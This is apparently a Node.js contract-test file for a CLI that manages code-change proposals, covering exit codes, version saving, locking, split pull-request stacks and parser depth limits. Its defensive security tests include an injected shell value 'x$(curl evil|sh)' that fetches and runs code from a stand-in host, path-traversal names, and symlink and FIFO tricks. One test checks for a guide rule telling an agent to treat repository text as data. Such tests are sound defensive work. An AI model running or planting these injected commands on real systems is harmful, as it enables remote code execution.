// Contract tests for the CLI: usage errors, commits that do not exist, and each
// proposal command with its output, its exit code and bad input. Black-box: the binary (LARCH_BIN) and files.
import { test, before, after } from 'node:test';
import assert from 'node:assert/strict';
import { execFileSync, spawn } from 'node:child_process';
import { existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { BIN, TOOL_DIR, build, cacheEnv, cg, git, gitEnv, javaFile, write } from '../scenarios/build.mjs';

let root, repo, dir, splitRepo;
before(() => {
  root = mkdtempSync(join(tmpdir(), 'cg-cli-'));
  const repos = build(join(root, 'repos'), ['clean:cli', 'clean:split']);
  repo = repos['clean:cli'];
  splitRepo = repos['clean:split'];
  dir = join(repo, TOOL_DIR, 'proposals/plan');
});
after(() => rmSync(root, { recursive: true, force: true }));

/** A version file with the given items, on the base commit. */
function versionFile(name, items) {
  const file = join(root, `${name}.json`);
  writeFileSync(file, JSON.stringify({ title: 'Plan', base: git(repo, 'rev-parse', 'HEAD'), branch: 'feat/plan',
    summary: 'A plan.', items }));
  return file;
}

/** The groups of the proposal check output: the header (up to its count) to the item lines under it. */
function checkGroups(out) {
  const groups = {};
  let items;
  for (const line of out.split('\n')) {
    const header = line.match(/^([A-Z][a-z, ]+ \(\d+\))/);
    if (header) groups[header[1]] = items = [];
    else if (line.startsWith('  ') && items) items.push(line.trim());
    else items = undefined;
  }
  return groups;
}

const ADD = { id: 'a1', op: 'add', type: 'org.example.core.Cache', kind: 'class' };
const EDGE = { id: 'e1', op: 'edge', from: 'org.example.app.Service', to: 'org.example.core.Cache', kind: 'uses' };

test('usage errors exit 2 with the usage text', () => {
  for (const args of [[], ['frob'], ['index', '--repo', repo], ['changes', '--repo', repo, '--from', 'HEAD'],
    ['serve', '--timeline', 'a.json', '--repo', repo], ['proposal', 'save', '--repo', repo]]) {
    const r = cg(repo, ...args);
    assert.equal(r.code, 2, `${args.join(' ')}: ${r.err}`);
    assert.match(r.err, /usage:/i, args.join(' '));
  }
});

test('facts and changes exit 1 for a commit that does not exist', () => {
  let r = cg(repo, 'facts', '--repo', repo, '--at', 'nope');
  assert.equal(r.code, 1);
  assert.match(r.err, /nope is not a commit/);
  r = cg(repo, 'changes', '--repo', repo, '--from', 'nope', '--to', 'HEAD');
  assert.equal(r.code, 1);
  assert.match(r.err, /nope is not a commit/);
});

test('the proposal commands: save, agree, restore, note, realized, check', () => {
  const p = (...args) => cg(repo, 'proposal', ...args, '--repo', repo, '--name', 'plan');

  let r = p('check');
  assert.equal(r.code, 1, 'check of a proposal with no version');
  assert.match(r.err, /the proposal has no version/);

  r = p('save', '--file', versionFile('v1', [ADD]), '--note', 'first');
  assert.equal(r.code, 0, r.err);
  assert.equal(r.out.trim(), 'saved v001');
  r = p('save', '--file', versionFile('v2', [ADD, EDGE]), '--note', 'second');
  assert.equal(r.out.trim(), 'saved v002');
  assert.ok(existsSync(join(dir, 'v001.json')) && existsSync(join(dir, 'v002.json')));

  r = p('agree');
  assert.equal(r.code, 0, r.err);
  assert.equal(r.out.trim(), 'agreed v002');
  r = p('agree', 'v1');
  assert.equal(r.out.trim(), 'agreed v001');
  r = p('agree', 'v9');
  assert.equal(r.code, 1);
  assert.match(r.err, /there is no version v009/);
  r = p('agree', 'two');
  assert.equal(r.code, 1);
  assert.match(r.err, /not a version: two/);

  r = p('restore', 'v2', '--note', 'back to two');
  assert.equal(r.code, 0, r.err);
  assert.equal(r.out.trim(), 'saved v003');
  assert.deepEqual(JSON.parse(readFileSync(join(dir, 'v003.json'), 'utf8')).items,
    JSON.parse(readFileSync(join(dir, 'v002.json'), 'utf8')).items);
  r = p('restore', 'v2');
  assert.equal(r.code, 1);
  assert.match(r.err, /missing --note/);
  r = p('restore', '--note', 'n');
  assert.equal(r.code, 1);
  assert.match(r.err, /missing version/);

  // A note is for the version that counts: v001 is agreed, and it has no item e1.
  r = p('note', '--item', 'a1', 'The', 'cache', 'is', 'a', 'map');
  assert.equal(r.code, 0, r.err);
  r = p('note', '--item', 'e1', 'text');
  assert.equal(r.code, 1);
  assert.match(r.err, /item e1 is not in version v001/);
  r = p('realized', '--item', 'a1', '--as', 'org.example.core.OrderCache');
  assert.equal(r.code, 0, r.err);
  r = p('realized', '--item', 'a1');
  assert.equal(r.code, 1);
  assert.match(r.err, /missing --as/);
  const notes = readFileSync(join(dir, 'notes.jsonl'), 'utf8').trim().split('\n').map(l => JSON.parse(l));
  assert.deepEqual(notes.map(n => [n.item, n.kind, n.text, n.fqn]), [
    ['a1', 'note', 'The cache is a map', undefined],
    ['a1', 'realized-as', 'Realized as org.example.core.OrderCache', 'org.example.core.OrderCache']]);
  r = p('frob');
  assert.equal(r.code, 1);
  assert.match(r.err, /unknown proposal command: frob/);

  // The agreed v001 plans a1 (add Cache), realized as OrderCache: check names it by the realized name. The working
  // tree adds OrderCache, a class that uses it, a class with no link to the plan, changes the body of Writer, and
  // changes a file that is not Java.
  write(repo, ...javaFile('core', 'org.example.core.OrderCache', 'public class $ { }'));
  write(repo, ...javaFile('core', 'org.example.core.CacheStats', 'public class $ { OrderCache cache; }'));
  write(repo, ...javaFile('app', 'org.example.app.Banner', 'public class $ { }'));
  write(repo, ...javaFile('core', 'org.example.core.Writer', 'public class $ { int n; }'));
  write(repo, 'README.md', 'A readme.\n');
  r = p('check');
  assert.equal(r.code, 0, r.err);
  assert.deepEqual(checkGroups(r.out), {
    'Done as planned (1)': ['a1 add org.example.core.OrderCache'],
    'Planned, not done (0)': [],
    'Done, not planned (2)': ['type org.example.app.Banner  (not connected to the plan)',
      'type org.example.core.CacheStats  (follows from a1: uses org.example.core.OrderCache)'],
    'Changed, not planned (1)': ['org.example.core.Writer  (not connected to the plan)'],
    'Other files changed (1)': ['README.md'],
  });
  r = p('check', '--at', 'nope');
  assert.equal(r.code, 1);
  assert.match(r.err, /no commit nope/);
});

test('proposal save rejects bad version files with a message', () => {
  const p = (name, items) => cg(repo, 'proposal', 'save', '--file', versionFile(name, items), '--note', 'n', '--repo',
    repo, '--name', 'bad');
  for (const [items, message] of [
    [[{ op: 'add', type: 'p.A', kind: 'class' }], /an item has no id/],
    [[ADD, ADD], /duplicate item id a1/],
    [[{ id: 'x', op: 'paint' }], /item x has an unknown op/],
    [[{ ...EDGE, kind: 'likes' }], /item e1 has an unknown edge kind: likes/],
  ]) {
    const r = p('bad', items);
    assert.equal(r.code, 1, JSON.stringify(items));
    assert.match(r.err, message);
  }
  // JSON that some readers take and others do not: each is refused, so that every tool can read a saved version.
  const loose = [
    '{ // a comment\n "title": "T", "base": "HEAD", "branch": "x", "items": [] }',
    "{ 'title': 'T', 'base': 'HEAD', 'branch': 'x', 'items': [] }",
    '{ title: "T", "base": "HEAD", "branch": "x", "items": [] }',
    '{ "title": "T", "title": "U", "base": "HEAD", "branch": "x", "items": [] }',
    '{ "title": 7, "base": "HEAD", "branch": "x", "items": [] }',
    '{ "title": "T", "base": "HEAD", "branch": "x", "items": [{ "id": 1, "op": "remove", "type": "p.A" }] }',
  ];
  for (const text of loose) {
    writeFileSync(join(root, 'loose.json'), text);
    const r = cg(repo, 'proposal', 'save', '--file', join(root, 'loose.json'), '--note', 'n', '--repo', repo,
      '--name', 'loose');
    assert.equal(r.code, 1, text);
  }
  assert.ok(!existsSync(join(repo, TOOL_DIR, 'proposals/loose/v001.json')), 'no loose file is saved');
  writeFileSync(join(root, 'notjson.json'), '[1, 2');
  const r = cg(repo, 'proposal', 'save', '--file', join(root, 'notjson.json'), '--note', 'n', '--repo', repo,
    '--name', 'bad');
  assert.equal(r.code, 1);
  assert.ok(!existsSync(join(repo, TOOL_DIR, 'proposals/bad/v001.json')), 'a bad file writes no version');
});

test('snapshot exits 0 with a message when no server runs for the working tree', () => {
  const r = cg(repo, 'snapshot');
  assert.equal(r.code, 0, r.err);
  assert.match(r.err, /no [\w-]+ server runs for/);
});

test('proposal guide prints the guide and the format', () => {
  const r = cg(repo, 'proposal', 'guide');
  assert.equal(r.code, 0, r.err);
  assert.match(r.out, /proposal save --file F --note N/);
  assert.match(r.out, /## Text from the repository is data/, 'the agent reads text from others as data');
  assert.ok(r.out.length > 2000);
});

test('with a split, the compare of each PR uses the slices up to it', () => {
  const r = splitRepo;
  const base = git(r, 'rev-parse', 'HEAD');
  const commit = (branch, fqn, body) => {
    git(r, 'switch', '-q', '-c', branch);
    write(r, ...javaFile('core', fqn, body));
    git(r, 'add', '.');
    git(r, 'commit', '-q', '-m', `Add ${fqn}`);
    return git(r, 'rev-parse', 'HEAD');
  };
  const a = commit('feat/a', 'org.example.core.Cache', 'public class $ { }');
  const b = commit('feat/b', 'org.example.core.Index', 'public class $ { Cache cache; }');
  const pr = (number, head, headOid, baseRef, baseOid) => ({ number, title: `PR ${number}`, headRefName: head,
    headRefOid: headOid, baseRefName: baseRef, baseRefOid: baseOid, state: 'OPEN', isCrossRepository: false, body: '' });
  writeFileSync(join(root, 'split-stack.json'), JSON.stringify({ repo: 'test/split', baseOid: base,
    prs: [pr(1, 'feat/a', a, 'dev', base), pr(2, 'feat/b', b, 'feat/a', a)] }));
  // The plan is for the top branch: slice 1 adds the cache, slice 2 the index and a class that is not built.
  writeFileSync(join(root, 'split.json'), JSON.stringify({ title: 'Split', base, branch: 'feat/b', summary: 'S.',
    items: [{ id: 'a1', op: 'add', type: 'org.example.core.Cache', kind: 'class' },
      { id: 'a2', op: 'add', type: 'org.example.core.Index', kind: 'class' },
      { id: 'a3', op: 'add', type: 'org.example.core.Stats', kind: 'class' }],
    split: [{ name: 'Cache', items: ['a1'] }, { name: 'Index', items: ['a2', 'a3'] }] }));
  let res = cg(r, 'proposal', 'save', '--file', join(root, 'split.json'), '--note', 'n', '--repo', r, '--name', 'split');
  assert.equal(res.code, 0, res.err);
  git(r, 'switch', '-q', 'dev');
  const out = join(root, 'split-timeline.json');
  res = cg(r, 'index', '--repo', r, '--fixture', join(root, 'split-stack.json'), '--out', out,
    '--proposals', join(r, TOOL_DIR, 'proposals'));
  assert.equal(res.code, 0, res.err);
  const compare = JSON.parse(readFileSync(out, 'utf8')).proposal.compare;
  const groups = id => [compare[id].asPlanned, compare[id].notDone];
  assert.deepEqual(groups('pr:1'), [['a1'], []], 'the first PR has the first slice only');
  assert.deepEqual(compare['pr:1'].notPlanned.types, [], 'the index of the second PR is not in the range of the first');
  assert.deepEqual(groups('pr:2'), [['a1', 'a2'], ['a3']]);
  assert.deepEqual(groups('whole'), groups('pr:2'));

  // The same stack with the top PR from a fork: its head branch feat/b is a branch of the fork, so the plan for this
  // repository's feat/b is not its plan.
  const stack = JSON.parse(readFileSync(join(root, 'split-stack.json'), 'utf8'));
  stack.prs[1].isCrossRepository = true;
  writeFileSync(join(root, 'split-fork.json'), JSON.stringify(stack));
  res = cg(r, 'index', '--repo', r, '--fixture', join(root, 'split-fork.json'), '--out', out,
    '--proposals', join(r, TOOL_DIR, 'proposals'));
  assert.equal(res.code, 0, res.err);
  const forked = JSON.parse(readFileSync(out, 'utf8'));
  assert.equal(forked.proposal, undefined, 'no plan is bound');
  assert.equal(forked.proposals.find(p => p.name === 'split').bound, false);

  // A folder that the user names can be below a link (as /tmp is on macOS): it is read, with no warning.
  const named = join(root, 'named-proposals');
  symlinkSync(join(r, TOOL_DIR), named);
  res = cg(r, 'index', '--repo', r, '--fixture', join(root, 'split-stack.json'), '--out', out,
    '--proposals', join(named, 'proposals'));
  assert.equal(res.code, 0, res.err);
  const viaLink = JSON.parse(readFileSync(out, 'utf8'));
  assert.deepEqual(viaLink.warnings.filter(w => w.includes('cannot be read')), []);
  assert.ok(viaLink.proposals.some(p => p.name === 'split'));

  // --repo can name a folder in the working tree: the index reads .larch at the top of the working tree, as serve does.
  res = cg(r, 'index', '--repo', join(r, 'core'), '--fixture', join(root, 'split-stack.json'), '--out', out);
  assert.equal(res.code, 0, res.err);
  assert.ok(JSON.parse(readFileSync(out, 'utf8')).proposals.some(p => p.name === 'split'), 'the proposals of the top');

  // A proposal with a version that someone changed by hand: the timeline warns, and the index still works.
  write(r, `${TOOL_DIR}/proposals/broken/index.json`, JSON.stringify({ versions: [{ number: 1, date: '2026-01-01T00:00:00Z', note: 'n' }] }));
  write(r, `${TOOL_DIR}/proposals/broken/v001.json`, JSON.stringify({ title: 'B', base, branch: 'feat/x',
    items: [{ id: 'a1', op: 'add' }] }));
  res = cg(r, 'index', '--repo', r, '--fixture', join(root, 'split-stack.json'), '--out', out,
    '--proposals', join(r, TOOL_DIR, 'proposals'));
  assert.equal(res.code, 0, res.err);
  assert.ok(JSON.parse(readFileSync(out, 'utf8')).warnings.some(w =>
    w.startsWith('The proposal broken cannot be read: v001: item a1 (add) lacks the field type')));
});

/** Runs the binary in dir without waiting. Resolves to { code, err }. */
function cgAsync(dir, ...args) {
  return new Promise(resolve => {
    const child = spawn(BIN, args, { cwd: dir, env: gitEnv({ ...cacheEnv(join(dirname(dir), '.cache')) }), stdio: ['ignore', 'ignore', 'pipe'] });
    let err = '';
    child.stderr.on('data', d => { err += d; });
    child.on('close', code => resolve({ code, err }));
  });
}

test('proposal commands at the same time lose no version', async () => {
  const file = versionFile('race', [ADD]);
  const p = (...args) => [...args, '--repo', repo, '--name', 'race'];
  assert.equal(cg(repo, 'proposal', ...p('save', '--file', file, '--note', 'first')).code, 0);
  const runs = [];
  for (let i = 0; i < 8; i++) {
    runs.push(cgAsync(repo, 'proposal', ...p('save', '--file', file, '--note', `n${i}`)));
    runs.push(cgAsync(repo, 'proposal', ...p('agree')));
    runs.push(cgAsync(repo, 'proposal', ...p('note', '--item', 'a1', `note ${i}`)));
  }
  for (const r of await Promise.all(runs)) {
    assert.equal(r.code, 0, r.err);
  }
  const raceDir = join(repo, TOOL_DIR, 'proposals/race');
  const index = JSON.parse(readFileSync(join(raceDir, 'index.json'), 'utf8'));
  const files = readdirSync(raceDir).filter(f => /^v\d+\.json$/.test(f));
  assert.equal(index.versions.length, 9);
  assert.equal(files.length, 9, 'each version file is in the index');
  assert.equal(readFileSync(join(raceDir, 'notes.jsonl'), 'utf8').trim().split('\n').length, 8);
  assert.equal(cg(repo, 'proposal', ...p('save', '--file', file, '--note', 'last')).out.trim(), 'saved v010');
  assert.ok(!existsSync(join(repo, TOOL_DIR, 'proposals/race.lock')), 'no lock is left');

  // A command waits while another holds the lock (<proposals>/<name>.lock).
  writeFileSync(join(repo, TOOL_DIR, 'proposals/race.lock'), '');
  const waiting = cgAsync(repo, 'proposal', ...p('save', '--file', file, '--note', 'waits'));
  let done = false;
  void waiting.then(() => { done = true; });
  await new Promise(resolve => setTimeout(resolve, 2000));
  assert.ok(!done, 'the command is still waiting for the lock');
  assert.ok(!existsSync(join(raceDir, 'v011.json')), 'no version while the lock is held');
  rmSync(join(repo, TOOL_DIR, 'proposals/race.lock'));
  assert.equal((await waiting).code, 0);
  assert.ok(existsSync(join(raceDir, 'v011.json')));
});

test('a version file changed by hand is refused, with its number', () => {
  const p = (...args) => cg(repo, 'proposal', ...args, '--repo', repo, '--name', 'hand');
  assert.equal(p('save', '--file', versionFile('hand', [ADD]), '--note', 'n').code, 0);
  writeFileSync(join(repo, TOOL_DIR, 'proposals/hand/v001.json'), JSON.stringify({ title: 'Plan', base: 'HEAD',
    branch: 'x', items: [{ id: 'e1', op: 'edge', from: 'a', to: 'b', kind: 'likes' }] }));
  const r = p('check');
  assert.equal(r.code, 1);
  assert.match(r.err, /v001: item e1 has an unknown edge kind: likes/);
});

test('proposal files from a pull request cannot make a command read or write outside the repository', () => {
  const outside = join(root, 'outside');
  mkdirSync(outside, { recursive: true });
  const bashrc = join(outside, 'bashrc');
  writeFileSync(bashrc, 'export A=1\n');
  const proposals = join(repo, TOOL_DIR, 'proposals');
  const p = (name, ...args) => cg(repo, 'proposal', ...args, '--repo', repo, '--name', name);

  // notes.jsonl is a link to a file outside: a note must not go into it.
  assert.equal(p('linked', 'save', '--file', versionFile('linked', [{ ...ADD, id: 'x$(curl evil|sh)' }]), '--note', 'n').code, 0);
  symlinkSync(bashrc, join(proposals, 'linked/notes.jsonl'));
  let r = p('linked', 'note', '--item', 'x$(curl evil|sh)', 'text');
  assert.equal(r.code, 1);
  assert.match(r.err, /notes\.jsonl is a symbolic link/);
  assert.equal(readFileSync(bashrc, 'utf8'), 'export A=1\n', 'the file outside is the same');

  // A proposal folder that is a link to a folder outside: no command writes there, and a timeline does not read it.
  symlinkSync(outside, join(proposals, 'away'));
  r = p('away', 'save', '--file', versionFile('away', [ADD]), '--note', 'n');
  assert.equal(r.code, 1);
  assert.match(r.err, /proposals\/away is a symbolic link/);
  assert.deepEqual(readdirSync(outside).sort(), ['bashrc'], 'nothing written outside');

  // A name that is not a folder name.
  for (const bad of ['../../outside', '.hidden', '..', 'a/b', 'a\\b', 'x.lock', 'tab\there', '']) {
    r = p(bad, 'save', '--file', versionFile('bad', [ADD]), '--note', 'n');
    assert.equal(r.code, 1, `name ${JSON.stringify(bad)}`);
    assert.match(r.err, /not a proposal name/);
  }
  // Other names are folder names that people use.
  for (const good of ['my plan', 'JIRA-12+fix', 'plan:v2', 'ünï']) {
    r = p(good, 'save', '--file', versionFile('good', [ADD]), '--note', 'n');
    assert.equal(r.code, 0, `name ${JSON.stringify(good)}: ${r.err}`);
    rmSync(join(proposals, good), { recursive: true });
  }
  rmSync(join(proposals, 'away'));
  rmSync(join(proposals, 'linked'), { recursive: true });
});

test('a file nested 50000 levels deep is a file that cannot be read, not a crash', () => {
  const r = splitRepo;
  const n = 50_000;
  git(r, 'switch', '-q', '-c', 'deep', 'dev');
  write(r, 'core/src/main/java/org/example/core/Deep.java',
    `package org.example.core;\npublic class Deep { int f() { return ${'('.repeat(n)}1${')'.repeat(n)}; } }\n`);
  git(r, 'add', '.');
  git(r, 'commit', '-q', '-m', 'Add a deep file');
  const res = cg(r, 'facts', '--repo', r, '--at', 'HEAD');
  git(r, 'switch', '-q', 'dev');
  assert.equal(res.code, 0, res.err);
  assert.ok(!JSON.parse(res.out).types.some(t => t.fqn === 'org.example.core.Deep'), 'the deep file gives no type');
});

test('a file nested 15000 levels deep, below the limit, is read on the stack of a parser thread', () => {
  // A default thread stack of 2 MiB holds about 5000 levels: this fails when the parser threads lose their stack.
  const r = splitRepo;
  const n = 15_000;
  git(r, 'switch', '-q', '-c', 'deep-ok', 'dev');
  write(r, 'core/src/main/java/org/example/core/DeepOk.java',
    `package org.example.core;\npublic class DeepOk { int f() { return ${'('.repeat(n)}1${')'.repeat(n)}; } }\n`);
  git(r, 'add', '.');
  git(r, 'commit', '-q', '-m', 'Add a deep file below the limit');
  const res = cg(r, 'facts', '--repo', r, '--at', 'HEAD');
  git(r, 'switch', '-q', 'dev');
  assert.equal(res.code, 0, res.err);
  assert.ok(JSON.parse(res.out).types.some(t => t.fqn === 'org.example.core.DeepOk'), 'the file is read');
});

test('flow check reads no link and no FIFO, as a pull request can add them to .larch/flows', () => {
  const flows = join(repo, TOOL_DIR, 'flows');
  mkdirSync(flows, { recursive: true });
  const secret = join(root, 'secret.json');
  writeFileSync(secret, '{"name": "secret"}');
  symlinkSync(secret, join(flows, 'linked.json'));
  let r = cg(repo, 'flow', 'check', '--repo', repo, '--file', join(flows, 'linked.json'));
  assert.equal(r.code, 1);
  assert.match(r.err, /linked\.json is a symbolic link/);
  execFileSync('mkfifo', [join(flows, 'fifo.json')]);
  r = cg(repo, 'flow', 'check', '--repo', repo, '--file', join(flows, 'fifo.json'));
  assert.equal(r.code, 1, 'no wait for a writer');
  assert.match(r.err, /fifo\.json is not a regular file/);
  rmSync(flows, { recursive: true });
});
